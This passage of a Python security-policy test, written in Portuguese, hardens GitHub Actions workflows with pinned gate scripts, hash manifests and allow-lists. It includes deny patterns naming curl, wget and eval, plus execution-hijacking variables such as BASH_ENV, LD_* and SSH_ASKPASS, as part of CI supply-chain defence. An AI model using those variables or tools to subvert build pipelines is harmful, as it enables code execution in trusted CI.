ORIGEM_RUN = 'set -euo pipefail\ncase "$GITHUB_EVENT_NAME" in\n  pull_request) SHA=$(git rev-parse HEAD^1) ;;\n  push) SHA=$(git rev-parse HEAD) ;;\n  *) git fetch -q --no-tags origin main; SHA=$(git rev-parse FETCH_HEAD) ;;\nesac\nREF="${GITHUB_HEAD_REF:-$GITHUB_REF_NAME}"\nORIGEM=pessoa; case "$REF" in autofix/*|revert/*) ORIGEM=agente ;; esac\nCONFERIR=""\nif [ "$GITHUB_EVENT_NAME" != push ]; then\n  REMOTA=$(git ls-remote origin refs/heads/main | cut -f1)\n  [ "$REMOTA" = "$SHA" ] || { echo "::error::a main remota ($REMOTA) não é a referência desta execução ($SHA): atualize a branch e rode de novo"; exit 1; }\n  if [ "$ORIGEM" = agente ]; then git merge-base --is-ancestor "$SHA" HEAD || { echo "::error::a branch do agente não parte da main atual"; exit 1; }; fi\n  CONFERIR="--conferir-main origin"\nfi\necho "sha=$SHA" >> "$GITHUB_OUTPUT"; echo "origem=$ORIGEM" >> "$GITHUB_OUTPUT"; echo "conferir=$CONFERIR" >> "$GITHUB_OUTPUT"\necho "referência confiável: $SHA ($ORIGEM)"\n'
PORTAO_ENV = {"SHA": "${{ steps.origem.outputs.sha }}"}
PORTAO_RUN = 'set -euo pipefail\n[[ "$SHA" =~ ^[0-9a-f]{40}$ ]] || { echo "::error::SHA confiável inválido: $SHA"; exit 1; }\n# 29ª etapa (A28-04): a área de confiança é comparada pelos registros da árvore do git (caminho, tipo, modo e\n# objeto), não pelo conteúdo resolvido; link simbólico ou submódulo nela reprova, na referência, no commit\n# testado e no disco; e o disco precisa ser exatamente o commit testado (nada modificado, novo ou ignorado).\nARV_REF=$(git ls-tree -r -t --full-tree "$SHA" -- tests/seguranca .github)\nARV_TESTADA=$(git ls-tree -r -t --full-tree HEAD -- tests/seguranca .github)\nif printf \'%s\\n\' "$ARV_REF" "$ARV_TESTADA" | grep -qE \'^(120000|160000) \'; then\n  echo "::error::link simbólico ou submódulo na área de confiança (tests/seguranca ou .github)"; exit 1\nfi\nif [ -n "$(find tests/seguranca .github -type l -print -quit 2>/dev/null)" ]; then\n  echo "::error::link simbólico na área de confiança, no disco"; exit 1\nfi\n# Área de confiança extraída do commit confiável (por SHA) e conferida blob a blob com o git\nrm -rf .confiavel && mkdir .confiavel\ngit archive "$SHA" tests/seguranca .github | tar -x -C .confiavel\nESPERADO=$(git ls-tree -r "$SHA" -- tests/seguranca .github | awk \'{print $3}\' | sort | sha256sum)\nOBTIDO=$(cd .confiavel && find tests/seguranca .github -type f -print0 | xargs -0 git hash-object | sort | sha256sum)\n[ "$ESPERADO" = "$OBTIDO" ] || { echo "::error::a cópia da área de confiança não confere com o commit $SHA"; exit 1; }\nAGENTE=false; [ "${{ steps.origem.outputs.origem }}" = agente ] && AGENTE=true\nMUDOU=false\n[ "$ARV_REF" = "$ARV_TESTADA" ] || MUDOU=true\n[ -z "$(git status --porcelain --untracked-files=all --ignored=matching -- tests/seguranca .github)" ] || MUDOU=true\ndiff -rq tests/seguranca .confiavel/tests/seguranca >/dev/null 2>&1 || MUDOU=true\ndiff -rq .github .confiavel/.github >/dev/null 2>&1 || MUDOU=true\nif [ "$MUDOU" = true ] && [ "$AGENTE" = true ]; then\n  echo "::error::a branch do agente difere da main na área de confiança (tests/seguranca ou .github)"; exit 1\nfi\nif [ ! -d .confiavel/tests/seguranca ]; then\n  echo "::warning::a main ainda não tem testes guardiões (PR que os implanta): usando os da branch"\nelse\n  if [ "$MUDOU" = true ]; then\n    echo "::notice::PR de pessoa que muda a área de confiança: roda os guardiões da main e os da branch"\n    cp -a tests/seguranca /tmp/guardioes-da-branch\n    echo "proprios=sim" >> "$GITHUB_OUTPUT"\n  fi\n  rm -rf tests/seguranca && cp -a .confiavel/tests/seguranca tests/seguranca\n  echo "guardiões restaurados da main"\nfi\nrm -rf .confiavel\n'
TOPO_CI = {"name", True, "permissions", "env", "jobs"}
ENV_CI = {"PY": PY_DO_WORKFLOW}
CHAVES_JOB_CI = {"tipos": {"permissions", "runs-on", "steps", "timeout-minutes"}, "testes": {"if", "needs", "permissions", "runs-on", "steps", "timeout-minutes"}}
CHAVES_PASSO = {"name", "id", "run", "uses", "with", "env", "if", "timeout-minutes", "continue-on-error"}
ENV_PASSOS_CI = {'tipos|Guardiões vêm da main (o código testado não consegue trocá-los)': ['SHA'], 'tipos|Conferir o interpretador (A12-04), pelo script do commit confiável': ['ORIGEM', 'SHA'], 'guardioes-base|Guardiões vêm da main (o código testado não consegue trocá-los)': ['SHA'], 'guardioes-base|Conferir o interpretador (A12-04), pelo script do commit confiável': ['ORIGEM', 'SHA'], 'guardioes-base|Testes guardiões (versão da main)': ['SHA'], 'guardioes-nivel1|Guardiões vêm da main (o código testado não consegue trocá-los)': ['SHA'], 'guardioes-nivel1|Conferir o interpretador (A12-04), pelo script do commit confiável': ['ORIGEM', 'SHA'], 'guardioes-nivel1|Testes guardiões (versão da main)': ['SHA'], 'guardioes-a14|Guardiões vêm da main (o código testado não consegue trocá-los)': ['SHA'], 'guardioes-a14|Conferir o interpretador (A12-04), pelo script do commit confiável': ['ORIGEM', 'SHA'], 'guardioes-a14|Testes guardiões (versão da main)': ['SHA'], 'isolado|Guardiões vêm da main (o código testado não consegue trocá-los)': ['SHA'], 'isolado|Conferir o interpretador (A12-04), pelo script do commit confiável': ['ORIGEM', 'SHA'], 'isolado|Testes isolados (camadas A, B e C)': ['CONFERIR', 'HEAD_SHA', 'LIBERACAO_TOKEN', 'ORIGEM', 'PR', 'REPO', 'SHA'], 'pg17|Guardiões vêm da main (o código testado não consegue trocá-los)': ['SHA'], 'pg17|Conferir o interpretador (A12-04), pelo script do commit confiável': ['ORIGEM', 'SHA'], 'testes|Resultado de todos os jobs obrigatórios': ['R_GUARDIOES_A14', 'R_GUARDIOES_BASE', 'R_GUARDIOES_NIVEL1', 'R_ISOLADO', 'R_PG17', 'R_TIPOS']}
# comandos (palavras em posição de comando, também dentro de $( )) que o ci.yml usa; nenhum outro
COMANDOS_CI = {'case', 'node', '*', '/usr/bin/sha256sum', '/usr/bin/mkdir', 'cut', '1', 'exit', 'revert/*', '/usr/bin/id', 'cp', 'command', 'done', 'diff', 'echo', 'for', 'grep', 'find', 'git', 'mkdir', 'xargs', '[', 'cd', 'set', 'mktemp', 'sha256sum', 'fi', 'rm', 'awk', '/usr/bin/mktemp', 'tar', 'npm', 'push', 'sort', '$PY', '/usr/bin/curl', '/usr/bin/sudo', 'trap', 'bash', 'pull_request', 'esac', 'printf', '[['}
# toda linha que chama interpretador, executa arquivo ou monta comando: exatamente estas, por job (executável,
# argumentos, posição e contexto fixados pela igualdade da linha)
EXECUCOES_CI = {'tipos': ['OBTIDO=$(cd .confiavel && find tests/seguranca .github -type f -print0 | xargs -0 git hash-object | sort | sha256sum)', 'cd .confiavel && find tests/seguranca .github -type f -print0 | xargs -0 git hash-object | sort | sha256sum', 'bash "$T/conferir_interpretador.sh"', '$PY .github/ops/executar_testes.py conferir-node-host /tmp/node-host.json', 'npm ci --ignore-scripts --no-audit --no-fund', 'npm run typecheck', 'npm run lint'], 'guardioes-base': ['OBTIDO=$(cd .confiavel && find tests/seguranca .github -type f -print0 | xargs -0 git hash-object | sort | sha256sum)', 'cd .confiavel && find tests/seguranca .github -type f -print0 | xargs -0 git hash-object | sort | sha256sum', 'bash "$T/conferir_interpretador.sh"', '$PY .github/ops/executar_testes.py conferir-node-host /tmp/node-host.json', 'npm ci --ignore-scripts --no-audit --no-fund', '$PY .github/ops/executar_testes.py guardioes /tmp/camada-host-main.json $BASE politica_test.py:base validate_patch_test.py workflow_policy_test.py publicar_test.py migration_ops_test.mjs', '$PY .github/ops/executar_testes.py guardioes /tmp/camada-host-branch.json politica_test.py:base validate_patch_test.py workflow_policy_test.py publicar_test.py migration_ops_test.mjs', '/usr/bin/mkdir -p /tmp/nexo-pyyaml && /usr/bin/curl -fsSL --proto "=https" --retry 3 -o /tmp/nexo-pyyaml/PyYAML-6.0.2-cp313-cp313-manylinux_2_17_x86_64.manylinux2014_x86_64.whl "https://files.pythonhosted.org/packages/04/24/b7721e4845c2f162d26f50521b825fb061bc0a5afcf9a386840f23ea19fa/PyYAML-6.0.2-cp313-cp313-manylinux_2_17_x86_64.manylinux2014_x86_64.whl"'], 'guardioes-nivel1': ['OBTIDO=$(cd .confiavel && find tests/seguranca .github -type f -print0 | xargs -0 git hash-object | sort | sha256sum)', 'cd .confiavel && find tests/seguranca .github -type f -print0 | xargs -0 git hash-object | sort | sha256sum', 'bash "$T/conferir_interpretador.sh"', '$PY .github/ops/executar_testes.py conferir-node-host /tmp/node-host.json', 'npm ci --ignore-scripts --no-audit --no-fund', '$PY .github/ops/executar_testes.py guardioes /tmp/camada-host-main.json $BASE politica_test.py:nivel1', '$PY .github/ops/executar_testes.py guardioes /tmp/camada-host-branch.json politica_test.py:nivel1', '/usr/bin/mkdir -p /tmp/nexo-pyyaml && /usr/bin/curl -fsSL --proto "=https" --retry 3 -o /tmp/nexo-pyyaml/PyYAML-6.0.2-cp313-cp313-manylinux_2_17_x86_64.manylinux2014_x86_64.whl "https://files.pythonhosted.org/packages/04/24/b7721e4845c2f162d26f50521b825fb061bc0a5afcf9a386840f23ea19fa/PyYAML-6.0.2-cp313-cp313-manylinux_2_17_x86_64.manylinux2014_x86_64.whl"'], 'guardioes-a14': ['OBTIDO=$(cd .confiavel && find tests/seguranca .github -type f -print0 | xargs -0 git hash-object | sort | sha256sum)', 'cd .confiavel && find tests/seguranca .github -type f -print0 | xargs -0 git hash-object | sort | sha256sum', 'bash "$T/conferir_interpretador.sh"', '$PY .github/ops/executar_testes.py conferir-node-host /tmp/node-host.json', 'npm ci --ignore-scripts --no-audit --no-fund', '$PY .github/ops/executar_testes.py guardioes /tmp/camada-host-main.json $BASE politica_test.py:a14', '$PY .github/ops/executar_testes.py guardioes /tmp/camada-host-branch.json politica_test.py:a14', '/usr/bin/mkdir -p /tmp/nexo-pyyaml && /usr/bin/curl -fsSL --proto "=https" --retry 3 -o /tmp/nexo-pyyaml/PyYAML-6.0.2-cp313-cp313-manylinux_2_17_x86_64.manylinux2014_x86_64.whl "https://files.pythonhosted.org/packages/04/24/b7721e4845c2f162d26f50521b825fb061bc0a5afcf9a386840f23ea19fa/PyYAML-6.0.2-cp313-cp313-manylinux_2_17_x86_64.manylinux2014_x86_64.whl"'], 'isolado': ['OBTIDO=$(cd .confiavel && find tests/seguranca .github -type f -print0 | xargs -0 git hash-object | sort | sha256sum)', 'cd .confiavel && find tests/seguranca .github -type f -print0 | xargs -0 git hash-object | sort | sha256sum', 'bash "$T/conferir_interpretador.sh"', '$PY .github/ops/executar_testes.py conferir-node-host /tmp/node-host.json', 'npm ci --ignore-scripts --no-audit --no-fund', 'GH_TOKEN="$LIBERACAO_TOKEN" SHA_CONFIAVEL="$SHA" $PY .github/ops/liberar_integridade.py /tmp/camada-isolada.json', '/usr/bin/mkdir -p /tmp/nexo-pyyaml && /usr/bin/curl -fsSL --proto "=https" --retry 3 -o /tmp/nexo-pyyaml/PyYAML-6.0.2-cp313-cp313-manylinux_2_17_x86_64.manylinux2014_x86_64.whl "https://files.pythonhosted.org/packages/04/24/b7721e4845c2f162d26f50521b825fb061bc0a5afcf9a386840f23ea19fa/PyYAML-6.0.2-cp313-cp313-manylinux_2_17_x86_64.manylinux2014_x86_64.whl"'], 'pg17': ['OBTIDO=$(cd .confiavel && find tests/seguranca .github -type f -print0 | xargs -0 git hash-object | sort | sha256sum)', 'cd .confiavel && find tests/seguranca .github -type f -print0 | xargs -0 git hash-object | sort | sha256sum', 'bash "$T/conferir_interpretador.sh"', '$PY .github/ops/executar_testes.py conferir-node-host /tmp/node-host.json', 'npm ci --ignore-scripts --no-audit --no-fund', '(cd "$PGI" && npm ci --ignore-scripts --no-audit --no-fund >/dev/null)', 'node .github/ops/pg17/ligar.mjs "$PGI/node_modules/@embedded-postgres/linux-x64"', 'command -v node', 'REF=$($PY -c \'import json; print(json.load(open(".github/ops/node-referencia.json"))["sha256_binario"]["linux-x64"])\')', '$PY -c \'import json; print(json.load(open(".github/ops/node-referencia.json"))["sha256_binario"]["linux-x64"])\'', 'bash .github/ops/pg17/rodar.sh "$PGI/node_modules" "$PGI/node"', '$PY tests/seguranca/pg17_test.py "$PGI/node_modules" "$PGI/node"']}
RX_EXECUCAO = re.compile(r"^(?:bash|sh|dash|zsh|ksh|\$PY|node|npm|npx|python[\d.]*|/usr/bin/python[\d.]*|perl|ruby|php|command|env|/usr/bin/env|xargs|exec|eval|source|\.|busybox|timeout|nohup|nice|stdbuf|setsid|script|expect|make|gh|curl|/usr/bin/curl|wget)$")
# variáveis que mudam o que o shell, o git, o node ou o Python executam: proibidas em qualquer nível de qualquer workflow
ENV_PERIGOSO = re.compile(r"^(?:BASH_ENV|ENV|BASH_FUNC_.*|SHELLOPTS|BASHOPTS|PROMPT_COMMAND|PS4|IFS|CDPATH|PATH|LD_\w*|GIT_\w*|NODE_OPTIONS|NODE_PATH|NODE_\w*|NPM_CONFIG_\w*|npm_config_\w*|PYTHON\w*|PERL\w*|RUBY\w*|GCONV_PATH|HOSTALIASES|LOCPATH|MALLOC_\w*|TMPDIR|HOME|XDG_\w*|SSH_\w*|GNUPGHOME|EDITOR|VISUAL|PAGER|GIT_ASKPASS|SSH_ASKPASS|SUDO_ASKPASS)$", re.I)
MANIFESTO = os.path.join(os.path.dirname(os.path.abspath(__file__)), "workflows-aprovados.json")


def _canon(x):
    return hashlib.sha256(json.dumps(x, sort_keys=True, ensure_ascii=False, default=str).encode()).hexdigest()


def manifesto_de(wfs):
    """O que cada workflow é, por hash canônico: o nível do workflow (sem os jobs), cada job (sem os passos) e cada passo."""
    m = {}
    for f, y in sorted(wfs.items()):
        y = y or {}
        jobs = {}
        for nj, j in (y.get("jobs") or {}).items():
            jobs[nj] = {"job": _canon({k: v for k, v in j.items() if k != "steps"}),
                        "passos": [[str(x.get("name") or x.get("uses") or (x.get("run") or "").split("\n")[0])[:90], _canon(x)] for x in j.get("steps", []) or []]}
        m[f] = {"workflow": _canon({str(k): v for k, v in y.items() if k != "jobs"}), "jobs": jobs}
    return m


def problemas_manifesto(wfs):
    try:
        aprovado = json.load(open(MANIFESTO, encoding="utf-8"))
    except (OSError, ValueError) as e:
        return [f"manifesto dos workflows ilegível: {e}"]
    atual = manifesto_de(wfs)
    probs = []
    for f in sorted(set(aprovado) | set(atual)):
        a, b = aprovado.get(f), atual.get(f)
        if a is None or b is None:
            probs.append(f"{f}: workflow {'novo' if a is None else 'removido'} fora do manifesto")
            continue
        if a["workflow"] != b["workflow"]:
            probs.append(f"{f}: nível do workflow (on, env, permissions, defaults, concurrency…) diferente do aprovado")
        for nj in sorted(set(a["jobs"]) | set(b["jobs"])):
            ja, jb = a["jobs"].get(nj), b["jobs"].get(nj)
            if ja is None or jb is None:
                probs.append(f"{f}/{nj}: job {'novo' if ja is None else 'removido'} fora do manifesto")
                continue
            if ja["job"] != jb["job"]:
                probs.append(f"{f}/{nj}: configuração do job (runs-on, env, container, services, defaults, needs…) diferente da aprovada")
            if ja["passos"] != jb["passos"]:
                dif = [i for i in range(max(len(ja["passos"]), len(jb["passos"]))) if ja["passos"][i:i + 1] != jb["passos"][i:i + 1]]
                probs.append(f"{f}/{nj}: passos diferentes dos aprovados (posições {dif[:5]})")
    return probs


def problemas_estrutura(wfs):
    """Nível do workflow, job e passo por lista positiva no ci.yml; em todos os workflows, nada de defaults, container,
    services, shell de passo, env perigoso nem gravação em GITHUB_ENV/GITHUB_PATH fora do que já existe."""
    probs = []
    for f, y in wfs.items():
        y = y or {}
        if "defaults" in y:
            probs.append(f"{f}: defaults no nível do workflow")
        for k in (y.get("env") or {}):
            if ENV_PERIGOSO.match(str(k)):
                probs.append(f"{f}: env perigoso no workflow: {k}")
        for nj, j in (y.get("jobs") or {}).items():
            for chave in ("defaults", "container", "services", "uses", "strategy"):
                if chave in j:
                    probs.append(f"{f}/{nj}: {chave} no job")
            if j.get("runs-on") != "ubuntu-latest":
                probs.append(f"{f}/{nj}: runs-on diferente de ubuntu-latest")
            for k in (j.get("env") or {}):
                if ENV_PERIGOSO.match(str(k)):
                    probs.append(f"{f}/{nj}: env perigoso no job: {k}")
            for x in j.get("steps", []) or []:
                if "shell" in x:
                    probs.append(f"{f}/{nj}: shell próprio num passo ({x.get('shell')})")
                if set(x) - CHAVES_PASSO:
                    probs.append(f"{f}/{nj}: chave de passo fora da lista: {sorted(set(map(str, x)) - CHAVES_PASSO)}")
                for k in (x.get("env") or {}):
                    if ENV_PERIGOSO.match(str(k)):
                        probs.append(f"{f}/{nj}: env perigoso num passo: {k}")
                for l in linhas_logicas(x):
                    if re.search(r"GITHUB_ENV|GITHUB_PATH", l) and f == "ci.yml":
                        probs.append(f"ci.yml/{nj}: grava em GITHUB_ENV/GITHUB_PATH")
    ci = wfs.get("ci.yml") or {}
    if set(ci) != TOPO_CI:
        probs.append(f"ci.yml: chaves do topo fora da lista: {sorted(map(str, ci))}")
    if (ci.get("env") or {}) != ENV_CI:
        probs.append("ci.yml: env do workflow diferente do aprovado (só PY)")
    for nj, j in (ci.get("jobs") or {}).items():
        if set(j) != CHAVES_JOB_CI.get(nj, CHAVES_JOB_CI["tipos"]):
            probs.append(f"ci.yml/{nj}: chaves do job fora da lista: {sorted(map(str, j))}")
        for x in j.get("steps", []) or []:
            if "actions/checkout@" in str(x.get("uses", "")) and x != CHECKOUT_CI:
                probs.append(f"ci.yml/{nj}: checkout diferente do aprovado (with: só persist-credentials false e fetch-depth 0)")
            chave = f"{nj}|{x.get('name')}"
            if sorted(x.get("env") or {}) != ENV_PASSOS_CI.get(chave, []):
                probs.append(f"ci.yml/{nj}: env do passo {x.get('name')!r} fora da lista positiva: {sorted(x.get('env') or {})}")
    return probs


def problemas_execucao_ci(ci):
    """No ci.yml: só os comandos de COMANDOS_CI; toda linha que chama interpretador, executa arquivo, roda comando por
    caminho ou monta comando precisa estar em EXECUCOES_CI do próprio job; git sem -c, config, alias ou exec-path."""
    probs = []
    for nj, j in (ci.get("jobs") or {}).items():
        permitidas = EXECUCOES_CI.get(nj, [])
        for x in j.get("steps", []) or []:
            for l in linhas_logicas(x):
                for alvo in [l] + substituicoes(l):
                    cmds = palavras_de_comando(alvo)
                    if cmds is None:
                        probs.append(f"{nj}: linha que não se deixa analisar: {alvo[:70]}")
                        continue
                    fora = [c for c in cmds if c not in COMANDOS_CI]
                    if fora:
                        probs.append(f"{nj}: comando fora da lista positiva {fora[:3]}: {alvo[:70]}")
                    if any(RX_EXECUCAO.match(c) or not re.fullmatch(r"[A-Za-z_\[][\w\[\]-]*|/usr/bin/[\w-]+|\*|1|pull_request|push|revert/\*", c) for c in cmds) \
                       and alvo not in permitidas and not alvo.startswith(("/usr/bin/sudo -n ", "trap '/usr/bin/sudo -n ")):
                        probs.append(f"{nj}: execução fora da lista positiva: {alvo[:90]}")
                    if re.search(r"\bgit\b(?:\s+-\S+)*\s+(?:-c\b|config\b|--exec-path|--config-env|-C\b)|\balias\.", alvo):
                        probs.append(f"{nj}: git com configuração na linha de comando: {alvo[:70]}")
    return probs



def problemas_portao(cj):
    """Ordem obrigatória em todo job que executa algo da branch: checkout → origem confiável → portão → [disco de volta
    ao commit testado, em tipos, isolado e pg17] → interpretador conferido pelo script do commit confiável → setup-node e o
    resto. Checkout, origem e portão idênticos aos do guardioes-base; a origem e o portão não executam arquivo nenhum do
    repositório; o passo do interpretador é exatamente RUN_INTERPRETADOR, com o SHA vindo só da saída da origem."""
    probs = []
    ref = cj.get("guardioes-base", {}).get("steps", [])
    if len(ref) < 4:
        return ["guardioes-base sem os passos de referência"]
    orig, port = ref[1], ref[2]
    # 29ª etapa (A28-02): o texto aprovado, não só "igual entre os jobs"
    if ref[0] != CHECKOUT_CI:
        probs.append("checkout diferente do aprovado")
    if orig != {"name": ORIGEM_NOME, "id": "origem", "run": ORIGEM_RUN}:
        probs.append("origem confiável diferente do texto aprovado (ORIGEM_RUN)")
    if port != {"name": PASSO_PORTAO, "id": "guardioes", "env": PORTAO_ENV, "run": PORTAO_RUN}:
        probs.append("portão diferente do texto aprovado (PORTAO_RUN)")
    if orig.get("id") != "origem" or set(orig) != {"name", "id", "run"} or EXECUTA_ARQUIVO.search(codigo_shell(run_de(orig))):
        probs.append("origem de referência: precisa ser só código inline (sem executar arquivo do repositório)")
    if port.get("name") != PASSO_PORTAO or port.get("id") != "guardioes" or EXECUTA_ARQUIVO.search(codigo_shell(run_de(port))):
        probs.append("portão de referência: precisa ser só código inline (sem executar arquivo do repositório)")
    if (port.get("env") or {}) != {"SHA": "${{ steps.origem.outputs.sha }}"}:
        probs.append("portão de referência: o SHA confiável precisa vir só da saída da origem")
    for nj in CI_JOBS:
        st = cj.get(nj, {}).get("steps", [])
        if len(st) < 6:
            probs.append(f"{nj}: passos insuficientes")
            continue
        if st[0] != ref[0] or "actions/checkout@" not in str(st[0].get("uses", "")):
            probs.append(f"{nj}: o 1º passo precisa ser o checkout de referência")
        if st[1] != orig:
            probs.append(f"{nj}: o 2º passo precisa ser a origem confiável de referência")
        if st[2] != port:
            probs.append(f"{nj}: o 3º passo precisa ser o portão idêntico ao do guardioes-base")
        k = 3
        if nj in JOBS_COM_VOLTA:
            v = st[3]
            if v.get("name") != PASSO_VOLTA or v.get("if") != "steps.guardioes.outputs.proprios == 'sim'" or \
               run_de(v).strip() != "rm -rf tests/seguranca && cp -a /tmp/guardioes-da-branch tests/seguranca" or set(v) != {"name", "if", "run"}:
                probs.append(f"{nj}: o passo depois do portão não devolve o commit testado ao disco")
            k = 4
        it = st[k]
        if it.get("name") != PASSO_INTERPRETADOR or it.get("run") != RUN_INTERPRETADOR or it.get("env") != ENV_INTERPRETADOR or set(it) != {"name", "env", "run"}:
            probs.append(f"{nj}: depois do portão o próximo passo precisa ser a conferência do interpretador pelo script do commit confiável (exata)")
        if "setup-node" not in str(st[k + 1].get("uses", "")):
            probs.append(f"{nj}: depois do interpretador o próximo passo precisa ser o setup-node")
        if sum(1 for x in st if x.get("id") == "guardioes" or x.get("name") == PASSO_PORTAO) != 1:
            probs.append(f"{nj}: o portão precisa aparecer exatamente uma vez")
        if sum(1 for x in st if "conferir_interpretador" in run_de(x)) != 1:
            probs.append(f"{nj}: a conferência do interpretador precisa aparecer exatamente uma vez (só no passo confiável)")
        if any(re.search(r"(?:^|[\s;&|(])(?:bash|sh|source|\.)\s+\.?/?\.github/ops/conferir_interpretador\.sh", codigo_shell(run_de(x))) for x in st):
            probs.append(f"{nj}: conferir_interpretador.sh executado direto do disco da branch")
    return probs


def problemas_sudo(wfs):
    probs, achadas = [], {}
    for wf, y in wfs.items():
        env_wf = (y or {}).get("env") or {}
        if "PY" in env_wf and env_wf["PY"] != PY_DO_WORKFLOW:
            probs.append(f"{wf}: PY do workflow diferente do interpretador fixado")
        for nj, j in ((y or {}).get("jobs") or {}).items():
            if "PY" in (j.get("env") or {}):
                probs.append(f"{wf}/{nj}: PY redefinido no job")
            for x in j.get("steps", []) or []:
                if "PY" in (x.get("env") or {}):
                    probs.append(f"{wf}/{nj}: PY redefinido num passo")
                for l in linhas_logicas(x):
                    if privilegiada(l):
                        achadas.setdefault((wf, nj), []).append(l)
                if privilegiada(" ".join(str(v) for v in (x.get("with") or {}).values())) or privilegiada(str(x.get("shell", ""))):
                    probs.append(f"{wf}/{nj}: privilégio fora de run (with/shell)")
            if privilegiada(str(j.get("defaults", ""))) or privilegiada(str(j.get("container", ""))):
                probs.append(f"{wf}/{nj}: privilégio em defaults/container")
    for k in sorted(set(achadas) | set(SUDO_PERMITIDO)):
        tem, deve = sorted(achadas.get(k, [])), sorted(SUDO_PERMITIDO.get(k, []))
        if tem != deve:
            extra = [l for l in tem if l not in deve or tem.count(l) > deve.count(l)]
            falta = [l for l in deve if l not in tem]
            probs.append(f"{k[0]}/{k[1]}: comando privilegiado fora da lista positiva {extra[:2]} (faltam {len(falta)})")
    for (wf, nj), linhas in SUDO_PERMITIDO.items():
        for l in linhas:
            if not l.startswith(("/usr/bin/sudo -n /usr/bin/", "trap '/usr/bin/sudo -n /usr/bin/")):
                probs.append(f"lista positiva inválida: {l[:60]}")
    return probs


def problemas_dinamicos(ci):
    """No ci.yml: nenhuma execução montada em tempo de execução e nenhum comando chamado por variável (só $PY)."""
    probs = []
    for nj, j in (ci.get("jobs") or {}).items():
        for x in j.get("steps", []) or []:
            if str(x.get("shell", "bash")) not in ("bash",):
                probs.append(f"{nj}: shell alternativo")
            for l in linhas_logicas(x):
                for alvo in [l] + substituicoes(l):
                    for rx, nome in DINAMICO:
                        if re.search(rx, alvo):
                            probs.append(f"{nj}: {nome}: {alvo[:70]}")
                    cmds = palavras_de_comando(alvo)
                    if cmds is None:
                        probs.append(f"{nj}: linha que não se deixa analisar: {alvo[:70]}")
                        continue
                    for c in cmds:
                        if c.startswith("$") and c not in ("$PY",):
                            probs.append(f"{nj}: comando chamado por variável ({c}): {alvo[:70]}")
    return probs


def problemas_artefatos(wfs):
    probs, achados = [], []
    for wf, y in wfs.items():
        for nj, j in ((y or {}).get("jobs") or {}).items():
            if "uses" in j:
                probs.append(f"{wf}/{nj}: workflow reutilizável (uses no job)")
            for x in j.get("steps", []) or []:
                u = str(x.get("uses", ""))
                if wf == "ci.yml" and u and u not in USES_CI:
                    probs.append(f"ci.yml/{nj}: ação fora da lista positiva do ci.yml: {u}")
                if u and ARTEFATO.search(u.split("@")[0] + "@"):
                    achados.append((wf, nj, u, str((x.get("with") or {}).get("name", ""))))
                elif u.startswith(("./", "docker://")):
                    probs.append(f"{wf}/{nj}: ação local ou de contêiner: {u}")
                for l in linhas_logicas(x):
                    if ARTEFATO_RUN.search(l) and not (wf == "ops-isolamento.yml" and l.startswith("for v in ")):
                        probs.append(f"{wf}/{nj}: transferência de artefato por comando: {l[:70]}")
    if sorted(achados) != ARTEFATOS_PERMITIDOS:
        probs.append(f"artefatos fora da lista positiva: {[a for a in achados if a not in ARTEFATOS_PERMITIDOS][:3]} "
                     f"(faltam {[a for a in ARTEFATOS_PERMITIDOS if a not in achados][:2]})")
    if any(a[0] == "ci.yml" for a in achados):
        probs.append("ci.yml transfere artefatos entre jobs")
    return probs


def politica_28(cj, wfs):
    print("# 28ª etapa: portão antes de tudo da branch (A27-03), sudo e artefatos por lista positiva (A27-04)")
    p = problemas_portao(cj)
    check("A27-03: em todos os jobs (inclusive tipos) o portão é o 4º passo, depois só de checkout, interpretador e origem, "
          "antes do setup-node, do npm ci e de qualquer script ou configuração da branch", not p, str(p))
    p = problemas_sudo(wfs)
    check("A27-04: todo comando privilegiado dos workflows está na lista positiva exata (executável, argumentos, encadeamento), uma vez cada", not p, str(p))
    p = problemas_dinamicos(load("ci.yml"))
    check("A27-04: o ci.yml não monta nem executa comando dinamicamente (eval, shell -c, base64, escapes, comando por variável…)", not p, str(p))
    p = problemas_artefatos(wfs)
    check("A27-04: nenhum artefato no ci.yml; nos demais workflows só os da lista positiva exata (ação fixada e nome)", not p, str(p))
    p = problemas_estrutura(wfs)
    check("A28-02: estrutura por lista positiva (topo, jobs, passos, checkout, env) e nada de defaults, container, services, "
          "shell de passo ou env perigoso (BASH_ENV, GIT_*, NODE_OPTIONS…) em nenhum workflow", not p, str(p))
    p = problemas_execucao_ci(wfs.get("ci.yml") or {})
    check("A28-01: no ci.yml só os comandos aprovados, e toda execução de interpretador, arquivo ou comando montado é uma "
          "linha exata da lista positiva do job", not p, str(p))
    p = problemas_manifesto(wfs)
    check("A28-01/A28-02: os cinco workflows são exatamente os aprovados (manifesto por hash: nível do workflow, cada job e "
          "cada passo, inclusive os ops-*)", not p, str(p))


def interpretador_confiavel_28():
    """Complemento da 28ª etapa: o passo do interpretador, tirado do ci.yml real, executado num repositório descartável.
    O commit confiável e o checkout da branch têm conferir_interpretador.sh DIFERENTES (o da branch grava uma marca):
    roda o do commit confiável, byte a byte; o do disco e o da branch nunca rodam; SHA inválido, objeto que não é commit
    e commit confiável sem o script (branch do agente) reprovam sem executar nada; a cópia temporária é apagada."""
    import shutil
    import tempfile
    print("# 28ª etapa: o interpretador é conferido pelo script do commit confiável (passo real do ci.yml executado)")
    passo = next(x for x in load("ci.yml")["jobs"]["tipos"]["steps"] if x.get("name") == PASSO_INTERPRETADOR)
    base = tempfile.mkdtemp(prefix="interp28-")
    marca = os.path.join(base, "MARCA-DA-BRANCH")
    amb_git = {"PATH": "/usr/bin:/bin", "HOME": base, "GIT_AUTHOR_NAME": "t", "GIT_AUTHOR_EMAIL": "t@t", "GIT_COMMITTER_NAME": "t",
               "GIT_COMMITTER_EMAIL": "t@t", "GIT_CONFIG_NOSYSTEM": "1"}

    def git(*a, cwd):
        return subprocess.run(["git", "-c", "safe.directory=*", "-c", "commit.gpgsign=false", *a], cwd=cwd, capture_output=True, text=True,
                              env=amb_git, check=True).stdout.strip()

    def repo(com_script_confiavel=True):
        r = tempfile.mkdtemp(prefix="r-", dir=base)
        git("init", "-q", "-b", "main", cwd=r)
        os.makedirs(os.path.join(r, ".github", "ops"))
        if com_script_confiavel:
            open(os.path.join(r, ".github", "ops", "conferir_interpretador.sh"), "w").write('echo "SCRIPT-CONFIAVEL"\n')
        else:
            open(os.path.join(r, ".github", "ops", "outro"), "w").write("x\n")
        git("add", "-A", cwd=r)
        git("commit", "-qm", "main", cwd=r)
        confiavel = git("rev-parse", "HEAD", cwd=r)
        open(os.path.join(r, ".github", "ops", "conferir_interpretador.sh"), "w").write(f'echo "SCRIPT-DA-BRANCH"; touch "{marca}"\n')
        git("add", "-A", cwd=r)
        git("commit", "-qm", "branch", cwd=r)
        return r, confiavel

